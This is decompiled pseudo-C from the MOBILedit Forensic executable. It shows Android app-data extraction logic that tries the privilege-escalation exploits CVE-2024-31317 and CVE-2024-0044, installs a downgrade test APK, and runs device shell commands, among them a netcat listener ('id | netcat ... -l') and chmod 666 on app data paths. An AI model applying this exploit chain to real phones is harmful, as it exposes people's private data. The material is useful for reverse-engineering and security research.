  local_40 = QString::fromAscii_helper("secure_element",0xe);
  local_38 = QString::fromAscii_helper("radio",5);
  local_70 = (Data *)shared_null_exref;
  if (*(int *)(shared_null_exref + 4) < 4) {
    if (*(uint *)shared_null_exref < 2) {
      QListData::realloc((QListData *)&local_70,4);
    }
    else {
      FUN_1401108f0((QListData *)&local_70,4);
    }
  }
  pQVar5 = (QString *)&local_50;
  do {
    FUN_14010cec0((QListData *)&local_70,pQVar5);
    pQVar5 = pQVar5 + 8;
  } while (pQVar5 != local_30);
  _eh_vector_destructor_iterator_(&local_50,8,4,~QString_exref);
  bVar3 = QtPrivate::QStringList_contains((QStringList *)&local_70,local_60,1);
  if (bVar3) {
LAB_1403bdb40:
    pcVar9 = "platform";
LAB_1403bdb47:
    QString::operator=((QString *)&local_68,pcVar9);
  }
  else {
    bVar3 = QString::operator==(local_60,"network_stack");
    if (bVar3) {
      pcVar9 = "network_stack";
      goto LAB_1403bdb47;
    }
    bVar3 = QString::operator==(local_60,"bluetooth");
    if (bVar3) {
      pcVar9 = "bluetooth";
      if (*(int *)(*(longlong *)(param_1 + 8) + 0x1c) < 0x21) goto LAB_1403bdb40;
      goto LAB_1403bdb47;
    }
  }
  if (*(int *)(local_68 + 4) != 0) {
    local_58 = QString::fromAscii_helper("%1:targetSdkVersion=28",0x16);
    puVar6 = (undefined2 *)QChar::QChar((QChar *)local_res20,0x20);
    QString::arg((QString *)&local_58,param_2,&local_68,0,*puVar6);
    QString::~QString((QString *)&local_58);
    pDVar2 = local_70;
    if (*(int *)local_70 != 0) {
      if (*(int *)local_70 == -1) goto LAB_1403bdc7d;
      LOCK();
      iVar1 = *(int *)local_70;
      *(int *)local_70 = *(int *)local_70 + -1;
      UNLOCK();
      if (iVar1 != 1) goto LAB_1403bdc7d;
    }
    pQVar5 = (QString *)(local_70 + ((longlong)*(int *)(local_70 + 8) + 2) * 8);
    pQVar11 = (QString *)(local_70 + ((longlong)*(int *)(local_70 + 0xc) + 2) * 8);
    while (pQVar11 != pQVar5) {
      pQVar11 = pQVar11 + -8;
      QString::~QString(pQVar11);
    }
    QListData::dispose(pDVar2);
LAB_1403bdc7d:
    QString::~QString(local_60);
    QString::~QString((QString *)&local_68);
    return param_2;
  }
  QString::QString(param_2);
  pDVar2 = local_70;
  if (*(int *)local_70 != 0) {
    if (*(int *)local_70 == -1) goto LAB_1403bdbbf;
    LOCK();
    iVar1 = *(int *)local_70;
    *(int *)local_70 = *(int *)local_70 + -1;
    UNLOCK();
    if (iVar1 != 1) goto LAB_1403bdbbf;
  }
  pQVar5 = (QString *)(local_70 + ((longlong)*(int *)(local_70 + 8) + 2) * 8);
  pQVar11 = (QString *)(local_70 + ((longlong)*(int *)(local_70 + 0xc) + 2) * 8);
  while (pQVar11 != pQVar5) {
    pQVar11 = pQVar11 + -8;
    QString::~QString(pQVar11);
  }
  QListData::dispose(pDVar2);
LAB_1403bdbbf:
  QString::~QString(local_60);
  QString::~QString((QString *)&local_68);
  return param_2;
}


/* [VA: 0x1403bdce0 | MOBILeditForensic.exe.c:604336] */
void FUN_1403bdce0(undefined8 *param_1)

{
  FUN_1403be340((longlong *)*param_1);
  return;
}


/* [VA: 0x1403bdcf0 | MOBILeditForensic.exe.c:604345] */
undefined1 FUN_1403bdcf0(longlong *param_1)

{
  longlong *plVar1;
  int *piVar2;
  int iVar3;
  code *pcVar4;
  longlong lVar5;
  undefined1 uVar6;
  QObject *pQVar7;
  QByteArray *pQVar8;
  undefined8 uVar9;
  QTypedArrayData<> *local_res10;
  QObject *local_res18;
  QTypedArrayData<> *local_res20;
  longlong local_58;
  longlong *local_50;
  undefined *local_48;
  undefined1 local_40;
  undefined **local_38 [3];
  QByteArray local_20 [8];
  
  if (DAT_143664900 == (QObject *)0x0) {
    local_48 = &DAT_1436649d8;
    local_40 = 1;
    EnterCriticalSection((LPCRITICAL_SECTION)&DAT_1436649d8);
    if (DAT_143664900 == (QObject *)0x0) {
      local_res18 = (QObject *)FUN_140e361a4(0x50);
      pQVar7 = (QObject *)0x0;
      if (local_res18 != (QObject *)0x0) {
        pQVar7 = FUN_140531310(local_res18);
      }
      DAT_143664a00 = 1;
      DAT_143664900 = pQVar7;
    }
    LeaveCriticalSection((LPCRITICAL_SECTION)&DAT_1436649d8);
  }
  pQVar7 = DAT_143664900;
  local_res10 = QString::fromAscii_helper("ADG",3);
  FUN_140533060((longlong)pQVar7,&local_58,(QString *)&local_res10);
  QString::~QString((QString *)&local_res10);
  if (local_58 != 0) {
    local_res18 = (QObject *)QString::fromAscii_helper("DowngradeTest_v1.apk",0x14);
    pQVar8 = FUN_14052ea70(local_58,(QByteArray *)&local_res20,(QString *)&local_res18);
    QByteArray::operator=((QByteArray *)(param_1 + 3),pQVar8);
    QByteArray::~QByteArray((QByteArray *)&local_res20);
    QString::~QString((QString *)&local_res18);
    if (*(int *)(param_1[3] + 4) != 0) {
      pcVar4 = *(code **)(*param_1 + 0x10);
      local_res20 = QString::fromAscii_helper("id | netcat -s 127.0.0.1 -p 5005 -l",0x23);
      local_res18 = (QObject *)QString::fromAscii_helper("com.compelson.mefconnector",0x1a);
      (*pcVar4)(param_1,&local_res18,&local_res20);
      QString::~QString((QString *)&local_res18);
      QString::~QString((QString *)&local_res20);
      FUN_140301020(local_38);
      local_38[0] = qdrvman::CByteArrayOutputStream::vftable;
      QByteArray::QByteArray(local_20);
      uVar9 = FUN_1403bf490((longlong)param_1,0x138d,(longlong *)local_38,3000);
      uVar6 = (undefined1)uVar9;
      QByteArray::~QByteArray(local_20);
      FUN_140301040(local_38);
      goto LAB_1403bdea6;
    }
  }
  uVar6 = 0;
LAB_1403bdea6:
  if (local_50 != (longlong *)0x0) {
    LOCK();
    plVar1 = local_50 + 1;
    lVar5 = *plVar1;
    *(int *)plVar1 = (int)*plVar1 + -1;
    UNLOCK();
    if ((int)lVar5 == 1) {
      (**(code **)*local_50)(local_50);
      LOCK();
      piVar2 = (int *)((longlong)local_50 + 0xc);
      iVar3 = *piVar2;
      *piVar2 = *piVar2 + -1;
      UNLOCK();
      if (iVar3 == 1) {
        (**(code **)(*local_50 + 8))(local_50);
      }
    }
  }
  return uVar6;
}


/* [VA: 0x1403bdef0 | MOBILeditForensic.exe.c:604434] */
ulonglong FUN_1403bdef0(longlong *param_1)

{
  longlong *plVar1;
  int *piVar2;
  int iVar3;
  code *pcVar4;
  QTypedArrayData<> *pQVar5;
  longlong lVar6;
  undefined8 *puVar7;
  QArrayData *pQVar8;
  ulonglong uVar9;
  QByteArray *pQVar10;
  QArrayData *this;
  QByteArray *pQVar11;
  QTypedArrayData<> *local_res10;
  QTypedArrayData<> *local_res18;
  QTypedArrayData<> *local_res20;
  QByteArray local_e8 [8];
  undefined1 *local_e0;
  QChar *pQStack_d8;
  undefined1 *local_d0;
  undefined8 local_c8;
  longlong local_b8;
  QChar *pQStack_b0;
  QTypedArrayData<> *local_a8;
  QString local_a0 [8];
  QTypedArrayData<> *local_98;
  undefined **local_90 [3];
  QByteArray local_78 [8];
  undefined1 local_70 [8];
  longlong local_68;
  QChar *pQStack_60;
  undefined1 local_58 [8];
  undefined1 *local_50;
  QChar *pQStack_48;
  undefined1 local_40 [8];
  undefined1 *local_38;
  QChar *pQStack_30;
  
  FUN_140301020(local_90);
  local_90[0] = qdrvman::CByteArrayOutputStream::vftable;
  QByteArray::QByteArray(local_78);
  lVar6 = FUN_140399190((longlong *)param_1[1]);
  local_res10 = QString::fromAscii_helper
                          ("settings get global hidden_api_blacklist_exemptions",0x33);
  puVar7 = FUN_140bba5a0(lVar6,&local_b8,0x22,(QString *)&local_res10,local_90);
  (**(code **)(*(longlong *)*puVar7 + 0xa8))();
  if (pQStack_b0 != (QChar *)0x0) {
    LOCK();
    plVar1 = (longlong *)((longlong)pQStack_b0 + 8);
    lVar6 = *plVar1;
    *(int *)plVar1 = (int)*plVar1 + -1;
    UNLOCK();
    if ((int)lVar6 == 1) {
      (*(code *)**(undefined8 **)pQStack_b0)(pQStack_b0);
      LOCK();
      piVar2 = (int *)((longlong)pQStack_b0 + 0xc);
      iVar3 = *piVar2;
      *piVar2 = *piVar2 + -1;
      UNLOCK();
      if (iVar3 == 1) {
        (**(code **)(*(longlong *)pQStack_b0 + 8))(pQStack_b0);
      }
    }
  }
  QByteArray::QByteArray((QByteArray *)&local_res10,local_78);
  QString::operator=((QString *)(param_1 + 3),(QByteArray *)&local_res10);
  QByteArray::~QByteArray((QByteArray *)&local_res10);
  pcVar4 = *(code **)(*param_1 + 0x10);
  local_98 = QString::fromAscii_helper
                       ("touch %1/%2; echo 0 > %1/%3; chmod 666 %1/%2; chmod 666 %1/%3",0x3d);
  iVar3 = *(int *)(local_98 + 4);
  pQStack_b0 = QString::data((QString *)&local_98);
  local_b8 = (longlong)iVar3;
  local_res20 = QString::fromAscii_helper("unlockingStatus",0xf);
  iVar3 = *(int *)(local_res20 + 4);
  pQStack_d8 = QString::data((QString *)&local_res20);
  local_40[0] = 2;
  local_e0 = (undefined1 *)(longlong)iVar3;
  local_38 = (undefined1 *)(longlong)iVar3;
  pQStack_30 = pQStack_d8;
  local_res18 = QString::fromAscii_helper("unlockingData",0xd);
  iVar3 = *(int *)(local_res18 + 4);
  pQStack_d8 = QString::data((QString *)&local_res18);
  local_58[0] = 2;
  local_e0 = (undefined1 *)(longlong)iVar3;
  local_50 = (undefined1 *)(longlong)iVar3;
  pQStack_48 = pQStack_d8;
  local_res10 = QString::fromAscii_helper("/data/data/com.compelson.mefconnector",0x25);
  iVar3 = *(int *)(local_res10 + 4);
  pQStack_60 = QString::data((QString *)&local_res10);
  local_70[0] = 2;
  local_e0 = local_70;
  pQStack_d8 = (QChar *)local_58;
  local_d0 = local_40;
  local_c8 = 0;
  local_68 = (longlong)iVar3;
  QtPrivate::argToQString(local_a0,&local_b8,3,&local_e0);
  QString::~QString((QString *)&local_res10);
  QString::~QString((QString *)&local_res18);
  QString::~QString((QString *)&local_res20);
  local_a8 = QString::fromAscii_helper("com.compelson.mefconnector",0x1a);
  (*pcVar4)(param_1,&local_a8,local_a0);
  QString::~QString((QString *)&local_a8);
  QString::~QString(local_a0);
  QString::~QString((QString *)&local_98);
  QByteArray::QByteArray(local_e8,"0",-1);
  pQVar8 = QArrayData::allocate(8,8,1,0);
  local_res10 = (QTypedArrayData<> *)pQVar8;
  if (pQVar8 == (QArrayData *)0x0) {
    qBadAlloc();
  }
  pQVar11 = local_e8;
  this = pQVar8 + *(longlong *)(pQVar8 + 0x10);
  do {
    pQVar10 = pQVar11 + 8;
    QByteArray::QByteArray((QByteArray *)this,pQVar11);
    pQVar11 = pQVar10;
    this = (QArrayData *)(this + 8);
  } while (pQVar10 != (QByteArray *)&local_e0);
  *(undefined4 *)(pQVar8 + 4) = 1;
  uVar9 = FUN_1403c0b90((longlong)param_1,(longlong *)&local_res10,3000);
  pQVar5 = local_res10;
  if (*(int *)local_res10 != 0) {
    if (*(int *)local_res10 == -1) goto LAB_1403be2e4;
    LOCK();
    iVar3 = *(int *)local_res10;
    *(int *)local_res10 = *(int *)local_res10 + -1;
    UNLOCK();
    if (iVar3 != 1) goto LAB_1403be2e4;
  }
  pQVar10 = (QByteArray *)
            (local_res10 +
            *(longlong *)(local_res10 + 0x10) + (longlong)*(int *)(local_res10 + 4) * 8);
  for (pQVar11 = (QByteArray *)(local_res10 + *(longlong *)(local_res10 + 0x10)); pQVar11 != pQVar10
      ; pQVar11 = pQVar11 + 8) {
    QByteArray::~QByteArray(pQVar11);
  }
  QArrayData::deallocate((QArrayData *)pQVar5,8,8);
LAB_1403be2e4:
  _eh_vector_destructor_iterator_(local_e8,8,1,~QByteArray_exref);
  QByteArray::~QByteArray(local_78);
  FUN_140301040(local_90);
  return uVar9 & 0xff;
}


/* [VA: 0x1403be340 | MOBILeditForensic.exe.c:604583] */
undefined8 FUN_1403be340(longlong *param_1)

{
  int *piVar1;
  longlong *plVar2;
  int iVar3;
  char cVar4;
  longlong lVar5;
  undefined8 *puVar6;
  undefined8 uVar7;
  undefined8 *puVar8;
  longlong *plVar9;
  longlong *plVar10;
  char *pcVar11;
  longlong *plVar12;
  undefined8 unaff_RDI;
  longlong *plVar13;
  undefined8 uVar14;
  char *pcVar15;
  longlong *local_res8;
  longlong *local_48;
  longlong *plStack_40;
  longlong *local_38;
  longlong *local_30;
  
  plVar13 = (longlong *)0x0;
  lVar5 = FUN_1400e1f80();
  pcVar15 = "c:\\Build\\Temporary\\ExpressRelease2601\\qme\\src\\qunlocking\\AppDataExtractor.cpp";
  uVar14 = 5;
  puVar6 = FUN_140565240(lVar5,&local_res8,5,
                         "c:\\Build\\Temporary\\ExpressRelease2601\\qme\\src\\qunlocking\\AppDataExtractor.cpp"
                         ,0x18a);
  pcVar11 = "App data extractor init";
  QTextStream::operator<<((QTextStream *)*puVar6,"App data extractor init");
  if (local_res8 != (longlong *)0x0) {
    pcVar11 = (char *)0x1;
    (**(code **)*local_res8)();
  }
  if (param_1[1] != 0) {
    LOCK();
    piVar1 = (int *)(param_1[1] + 8);
    *piVar1 = *piVar1 + 1;
    UNLOCK();
  }
  local_48 = (longlong *)*param_1;
  plStack_40 = (longlong *)param_1[1];
  uVar7 = FUN_1403bedb0((longlong *)&local_48,pcVar11,uVar14,pcVar15);
  if ((char)uVar7 == '\0') {
    return unaff_RDI;
  }
  local_res8 = (longlong *)FUN_140e361a4(0x48);
  plVar12 = plVar13;
  if (local_res8 != (longlong *)0x0) {
    *local_res8 = 0;
    local_res8[1] = 0;
    *(undefined4 *)(local_res8 + 1) = 1;
    *(undefined4 *)((longlong)local_res8 + 0xc) = 1;
    *local_res8 = (longlong)std::_Ref_count_obj2<>::vftable;
    local_res8[2] = 0;
    local_res8[3] = 0;
    if (param_1[1] != 0) {
      LOCK();
      piVar1 = (int *)(param_1[1] + 8);
      *piVar1 = *piVar1 + 1;
      UNLOCK();
    }
    local_res8[2] = *param_1;
    local_res8[3] = param_1[1];
    local_res8[4] = 0;
    local_res8[5] = 0;
    local_res8[6] = (longlong)shared_null_exref;
    local_res8[7] = (longlong)shared_null_exref;
    *(undefined1 *)(local_res8 + 8) = 0;
    plVar12 = local_res8;
  }
  plVar2 = plVar12 + 2;
  if (param_1[1] != 0) {
    LOCK();
    piVar1 = (int *)(param_1[1] + 8);
    *piVar1 = *piVar1 + 1;
    UNLOCK();
  }
  local_48 = (longlong *)*param_1;
  plStack_40 = (longlong *)param_1[1];
  local_38 = plVar2;
  local_30 = plVar12;
  FUN_1403be790(plVar2,(longlong *)&local_48,uVar14,pcVar15);
  if ((int)plVar12[4] < 0xc) {
    local_res8 = (longlong *)FUN_140e361a4(0x28);
    if (local_res8 == (longlong *)0x0) {
      puVar6 = (undefined8 *)param_1[0xb];
      param_1[0xb] = 0;
    }
    else {
      if (plVar12 != (longlong *)0x0) {
        LOCK();
        *(int *)(plVar12 + 1) = (int)plVar12[1] + 1;
        UNLOCK();
      }
      local_48 = plVar2;
      plStack_40 = plVar12;
      puVar8 = FUN_1403bb4a0(local_res8,&local_48);
      puVar6 = (undefined8 *)param_1[0xb];
      param_1[0xb] = (longlong)puVar8;
    }
  }
  else {
    plVar9 = (longlong *)FUN_140e361a4(0x28);
    plVar10 = plVar13;
    local_res8 = plVar9;
    if (plVar9 != (longlong *)0x0) {
      if (plVar12 == (longlong *)0x0) {
        *plVar9 = (longlong)qunlocking::_anon_D427078B::CAppDataExtractorEngine::vftable;
        plVar9[1] = 0x10;
        plVar9[2] = 0;
      }
      else {
        LOCK();
        *(int *)(plVar12 + 1) = (int)plVar12[1] + 1;
        UNLOCK();
        *plVar9 = (longlong)qunlocking::_anon_D427078B::CAppDataExtractorEngine::vftable;
        plVar9[1] = 0;
        plVar9[2] = 0;
        LOCK();
        *(int *)(plVar12 + 1) = (int)plVar12[1] + 1;
        UNLOCK();
        plVar9[1] = (longlong)plVar2;
        plVar9[2] = (longlong)plVar12;
        LOCK();
        plVar10 = plVar12 + 1;
        lVar5 = *plVar10;
        *(int *)plVar10 = (int)*plVar10 + -1;
        UNLOCK();
        if ((int)lVar5 == 1) {
          (**(code **)*plVar12)(plVar12);
          LOCK();
          piVar1 = (int *)((longlong)plVar12 + 0xc);
          iVar3 = *piVar1;
          *piVar1 = *piVar1 + -1;
          UNLOCK();
          if (iVar3 == 1) {
            (**(code **)(*plVar12 + 8))(plVar12);
          }
        }
      }
      *plVar9 = (longlong)qunlocking::_anon_D427078B::CAppDataExtractorEngineCve_2024_31317::vftable
      ;
      QString::QString((QString *)(plVar9 + 3));
      *(undefined4 *)(plVar9 + 4) = 0;
      *plVar9 = (longlong)
                qunlocking::_anon_D427078B::CAppDataExtractorEngineCve_2024_31317_Android12AndNewer
                ::vftable;
      plVar10 = plVar9;
    }
    puVar6 = (undefined8 *)param_1[0xb];
    param_1[0xb] = (longlong)plVar10;
  }
  if (puVar6 != (undefined8 *)0x0) {
    (**(code **)*puVar6)(puVar6,1);
  }
  lVar5 = FUN_1400e1f80();
  puVar6 = FUN_140565240(lVar5,&local_res8,5,
                         "c:\\Build\\Temporary\\ExpressRelease2601\\qme\\src\\qunlocking\\AppDataExtractor.cpp"
                         ,0x195);
  QTextStream::operator<<((QTextStream *)*puVar6,"Trying CVE-2024-31317");
  if (local_res8 != (longlong *)0x0) {
    (**(code **)*local_res8)(local_res8,1);
  }
  cVar4 = (**(code **)(*(longlong *)param_1[0xb] + 8))();
  if (cVar4 == '\0') {
    if (((int)plVar12[4] == 0xc) || ((int)plVar12[4] == 0xd)) {
      lVar5 = FUN_1400e1f80();
      puVar6 = FUN_140565240(lVar5,&local_res8,5,
                             "c:\\Build\\Temporary\\ExpressRelease2601\\qme\\src\\qunlocking\\AppDataExtractor.cpp"
                             ,0x19a);
      QTextStream::operator<<((QTextStream *)*puVar6,"Trying CVE-2024-0044");
      if (local_res8 != (longlong *)0x0) {
        (**(code **)*local_res8)(local_res8,1);
      }
      plVar10 = (longlong *)FUN_140e361a4(0x20);
      local_res8 = plVar10;
      if (plVar10 != (longlong *)0x0) {
        if (plVar12 == (longlong *)0x0) {
          *plVar10 = (longlong)qunlocking::_anon_D427078B::CAppDataExtractorEngine::vftable;
          plVar10[1] = 0x10;
          plVar10[2] = 0;
        }
        else {
          LOCK();
          *(int *)(plVar12 + 1) = (int)plVar12[1] + 1;
          UNLOCK();
          *plVar10 = (longlong)qunlocking::_anon_D427078B::CAppDataExtractorEngine::vftable;
          plVar10[1] = 0;
          plVar10[2] = 0;
          LOCK();
          *(int *)(plVar12 + 1) = (int)plVar12[1] + 1;
          UNLOCK();
          plVar10[1] = (longlong)plVar2;
          plVar10[2] = (longlong)plVar12;
          LOCK();
          plVar13 = plVar12 + 1;
          lVar5 = *plVar13;
          *(int *)plVar13 = (int)*plVar13 + -1;
          UNLOCK();
          if ((int)lVar5 == 1) {
            (**(code **)*plVar12)(plVar12);
            LOCK();
            piVar1 = (int *)((longlong)plVar12 + 0xc);
            iVar3 = *piVar1;
            *piVar1 = *piVar1 + -1;
            UNLOCK();
            if (iVar3 == 1) {
              (**(code **)(*plVar12 + 8))(plVar12);
            }
          }
        }
        *plVar10 = (longlong)
                   qunlocking::_anon_D427078B::CAppDataExtractorEngineCve_2024_0044::vftable;
        QByteArray::QByteArray((QByteArray *)(plVar10 + 3));
        plVar13 = plVar10;
      }
      puVar6 = (undefined8 *)param_1[0xb];
      param_1[0xb] = (longlong)plVar13;
      if (puVar6 != (undefined8 *)0x0) {
        (**(code **)*puVar6)(puVar6,1);
      }
      cVar4 = (**(code **)(*(longlong *)param_1[0xb] + 8))();
      if (cVar4 != '\0') goto LAB_1403be73b;
    }
    puVar6 = (undefined8 *)param_1[0xb];
    param_1[0xb] = 0;
    if (puVar6 != (undefined8 *)0x0) {
      (**(code **)*puVar6)(puVar6,1);
    }
  }
LAB_1403be73b:
  if (plVar12 != (longlong *)0x0) {
    LOCK();
    plVar13 = plVar12 + 1;
    lVar5 = *plVar13;
    *(int *)plVar13 = (int)*plVar13 + -1;
    UNLOCK();
    if ((int)lVar5 == 1) {
      (**(code **)*plVar12)(plVar12);
      LOCK();
      piVar1 = (int *)((longlong)plVar12 + 0xc);
      iVar3 = *piVar1;
      *piVar1 = *piVar1 + -1;
      UNLOCK();
      if (iVar3 == 1) {
        (**(code **)(*plVar12 + 8))(plVar12);
      }
    }
  }
  return unaff_RDI;
}


/* [VA: 0x1403be790 | MOBILeditForensic.exe.c:604842] */
void FUN_1403be790(longlong *param_1,longlong *param_2,undefined8 param_3,undefined8 param_4)

{
  int *piVar1;
  longlong *plVar2;
  int iVar3;
  longlong *plVar4;
  QMapDataBase *pQVar5;
  bool bVar6;
  bool bVar7;
  int iVar8;
  QString *pQVar9;
  QMapDataBase *pQVar10;
  QMapNodeBase *pQVar11;
  undefined2 *puVar12;
  longlong lVar13;
  undefined8 *puVar14;
  longlong lVar15;
  longlong lVar16;
  QMapNodeBase *pQVar17;
  QMapNodeBase *pQVar18;
  QTypedArrayData<> *local_res8;
  longlong *local_res10;
  QTypedArrayData<> *local_res18;
  QString local_res20 [8];
  undefined8 in_stack_ffffffffffffff08;
  uint uVar20;
  undefined ***pppuVar19;
  undefined4 uVar21;
  undefined4 uVar22;
  undefined2 uVar23;
  longlong local_e8;
  QString local_e0 [8];
  QRegularExpressionMatchIterator local_d8 [8];
  QRegularExpressionMatch local_d0 [8];
  longlong local_c8;
  longlong lStack_c0;
  QByteArray local_b8 [8];
  QString local_b0 [8];
  QTypedArrayData<> *local_a8;
  QRegularExpression local_a0 [8];
  QString local_98 [8];
  QString local_90 [8];
  QString local_88 [8];
  undefined **local_80 [3];
  QByteArray local_68 [8];
  undefined8 local_60;
  longlong *local_58;
  
  uVar20 = (uint)((ulonglong)in_stack_ffffffffffffff08 >> 0x20);
  if (param_2[1] != 0) {
    LOCK();
    piVar1 = (int *)(param_2[1] + 8);
    *piVar1 = *piVar1 + 1;
    UNLOCK();
  }
  lVar13 = param_2[1];
  *param_1 = *param_2;
  plVar4 = (longlong *)param_1[1];
  param_1[1] = lVar13;
  local_res10 = param_2;
  if (plVar4 != (longlong *)0x0) {
    LOCK();
    plVar2 = plVar4 + 1;
    lVar13 = *plVar2;
    *(int *)plVar2 = (int)*plVar2 + -1;
    UNLOCK();
    if ((int)lVar13 == 1) {
      (**(code **)*plVar4)(plVar4);
      LOCK();
      piVar1 = (int *)((longlong)plVar4 + 0xc);
      iVar8 = *piVar1;
      *piVar1 = *piVar1 + -1;
      UNLOCK();
      if (iVar8 == 1) {
        (**(code **)(*plVar4 + 8))(plVar4);
      }
    }
  }
  if (param_1[1] != 0) {
    LOCK();
    piVar1 = (int *)(param_1[1] + 8);
    *piVar1 = *piVar1 + 1;
    UNLOCK();
  }
  local_c8 = *param_1;
  lStack_c0 = param_1[1];
  FUN_140ba7e20(&local_c8,(int *)(param_1 + 2),param_3,param_4);
  local_res8 = QString::fromAscii_helper("pm list packages -U --user 0",0x1c);
  FUN_1403c0340(param_1,local_98,(QString *)&local_res8);
  QString::~QString((QString *)&local_res8);
  local_res18 = QString::fromAscii_helper("package:([^\\s]+) uid:(\\d+)",0x1a);
  QRegularExpression::QRegularExpression(local_a0,&local_res18,0);
  QString::~QString((QString *)&local_res18);
  uVar22 = 0;
  pppuVar19 = (undefined ***)((ulonglong)uVar20 << 0x20);
  QRegularExpression::globalMatch(local_a0,local_d8,local_98,0,pppuVar19,0);
  bVar6 = QRegularExpressionMatchIterator::hasNext(local_d8);
  if (bVar6) {
    do {
      QRegularExpressionMatchIterator::next(local_d8);
      QRegularExpressionMatch::captured(local_d0,(int)local_e0);
      pQVar9 = (QString *)QRegularExpressionMatch::captured(local_d0,(int)local_90);
      iVar8 = QString::toInt(pQVar9,(bool *)0x0,10);
      local_res18 = (QTypedArrayData<> *)CONCAT44(local_res18._4_4_,iVar8);
      QString::~QString(local_90);
      if (1 < *(uint *)param_1[4]) {
        pQVar10 = QMapDataBase::createData();
        if (*(Color **)(param_1[4] + 0x10) != (Color *)0x0) {
          pQVar11 = FUN_1403bc4f0(*(Color **)(param_1[4] + 0x10),pQVar10);
          *(QMapNodeBase **)(pQVar10 + 0x10) = pQVar11;
          QMapNodeBase::setParent(pQVar11,(QMapNodeBase *)(pQVar10 + 8));
        }
        piVar1 = (int *)param_1[4];
        if (*piVar1 == 0) {
LAB_1403be981:
          FUN_1403bc700((QMapDataBase *)param_1[4]);
        }
        else if (*piVar1 != -1) {
          LOCK();
          iVar3 = *piVar1;
          *piVar1 = *piVar1 + -1;
          UNLOCK();
          if (iVar3 == 1) goto LAB_1403be981;
        }
        param_1[4] = (longlong)pQVar10;
        QMapDataBase::recalcMostLeftNode(pQVar10);
      }
      pQVar17 = *(QMapNodeBase **)(param_1[4] + 0x10);
      pQVar11 = (QMapNodeBase *)(param_1[4] + 8);
      pQVar18 = (QMapNodeBase *)0x0;
      bVar6 = true;
      if (pQVar17 == (QMapNodeBase *)0x0) {
LAB_1403be9fd:
        pppuVar19 = (undefined ***)CONCAT71((int7)((ulonglong)pppuVar19 >> 8),bVar6);
        FUN_1403bc620((QMapDataBase *)param_1[4],local_e0,(undefined4 *)&local_res18,pQVar11,bVar6);
      }
      else {
        do {
          pQVar11 = pQVar17;
          bVar6 = operator<((QString *)(pQVar11 + 0x18),local_e0);
          if (bVar6) {
            pQVar17 = *(QMapNodeBase **)(pQVar11 + 0x10);
          }
          else {
            pQVar17 = *(QMapNodeBase **)(pQVar11 + 8);
            pQVar18 = pQVar11;
          }
          bVar6 = !bVar6;
        } while (pQVar17 != (QMapNodeBase *)0x0);
        if (pQVar18 == (QMapNodeBase *)0x0) goto LAB_1403be9fd;
        bVar7 = operator<(local_e0,(QString *)(pQVar18 + 0x18));
        if (bVar7) goto LAB_1403be9fd;
        *(int *)(pQVar18 + 0x20) = iVar8;
      }
      uVar21 = (undefined4)((ulonglong)pppuVar19 >> 0x20);
      uVar23 = (undefined2)((uint)uVar22 >> 0x10);
      if (iVar8 < 10000) {
        if (*(longlong *)(param_1[5] + 0x10) != 0) {
          lVar13 = 0;
          lVar15 = *(longlong *)(param_1[5] + 0x10);
          do {
            if (*(int *)(lVar15 + 0x18) < iVar8) {
              lVar16 = *(longlong *)(lVar15 + 0x10);
            }
            else {
              lVar16 = *(longlong *)(lVar15 + 8);
              lVar13 = lVar15;
            }
            lVar15 = lVar16;
          } while (lVar16 != 0);
          if ((lVar13 != 0) && (*(int *)(lVar13 + 0x18) <= iVar8)) goto LAB_1403bec8f;
        }
        local_a8 = QString::fromAscii_helper("id -un %1",9);
        puVar12 = (undefined2 *)QChar::QChar((QChar *)&local_res8,0x20);
        uVar22 = CONCAT22(uVar23,*puVar12);
        pQVar9 = (QString *)
                 QString::arg((QString *)&local_a8,&local_c8,iVar8,0,CONCAT44(uVar21,10),uVar22);
        FUN_140301020(local_80);
        local_80[0] = qdrvman::CByteArrayOutputStream::vftable;
        QByteArray::QByteArray(local_68);
        lVar13 = FUN_140399190(param_1);
        pQVar9 = (QString *)QString::QString(local_88,pQVar9);
        pppuVar19 = local_80;
        puVar14 = FUN_140bba5a0(lVar13,&local_60,0x22,pQVar9,pppuVar19);
        FUN_1401191c0((longlong *)*puVar14);
        plVar4 = local_58;
        if (local_58 != (longlong *)0x0) {
          LOCK();
          plVar2 = local_58 + 1;
          lVar13 = *plVar2;
          *(int *)plVar2 = (int)*plVar2 + -1;
          UNLOCK();
          if ((int)lVar13 == 1) {
            (**(code **)*local_58)(local_58);
            LOCK();
            piVar1 = (int *)((longlong)plVar4 + 0xc);
            iVar3 = *piVar1;
            *piVar1 = *piVar1 + -1;
            UNLOCK();
            if (iVar3 == 1) {
              (**(code **)(*plVar4 + 8))(plVar4);
            }
          }
        }
        QByteArray::QByteArray(local_b8,local_68);
        QString::QString(local_b0,local_b8);
        QByteArray::~QByteArray(local_b8);
        QByteArray::~QByteArray(local_68);
        FUN_140301040(local_80);
        QString::trimmed(local_b0);
        QString::~QString(local_b0);
        QString::~QString((QString *)&local_c8);
        QString::~QString((QString *)&local_a8);
        if (*(int *)(local_e8 + 4) != 0) {
          if (1 < *(uint *)param_1[5]) {
            pQVar10 = QMapDataBase::createData();
            if (*(Color **)(param_1[5] + 0x10) != (Color *)0x0) {
              pQVar11 = FUN_1403bc430(*(Color **)(param_1[5] + 0x10),pQVar10);
              *(QMapNodeBase **)(pQVar10 + 0x10) = pQVar11;
              QMapNodeBase::setParent(pQVar11,(QMapNodeBase *)(pQVar10 + 8));
            }
            piVar1 = (int *)param_1[5];
            if (*piVar1 == 0) {
LAB_1403bec07:
              FUN_1403bc690((QMapDataBase *)param_1[5]);
            }
            else if (*piVar1 != -1) {
              LOCK();
              iVar3 = *piVar1;
              *piVar1 = *piVar1 + -1;
              UNLOCK();
              if (iVar3 == 1) goto LAB_1403bec07;
            }
            param_1[5] = (longlong)pQVar10;
            QMapDataBase::recalcMostLeftNode(pQVar10);
          }
          pQVar5 = (QMapDataBase *)param_1[5];
          pQVar10 = pQVar5 + 8;
          pQVar17 = (QMapNodeBase *)0x0;
          bVar6 = true;
          pQVar11 = *(QMapNodeBase **)(pQVar5 + 0x10);
          if (*(QMapNodeBase **)(pQVar5 + 0x10) != (QMapNodeBase *)0x0) {
            do {
              pQVar10 = (QMapDataBase *)pQVar11;
              if (*(int *)(pQVar10 + 0x18) < iVar8) {
                pQVar11 = *(QMapNodeBase **)(pQVar10 + 0x10);
              }
              else {
                pQVar11 = *(QMapNodeBase **)(pQVar10 + 8);
                pQVar17 = (QMapNodeBase *)pQVar10;
              }
              bVar6 = *(int *)(pQVar10 + 0x18) >= iVar8;
            } while (pQVar11 != (QMapNodeBase *)0x0);
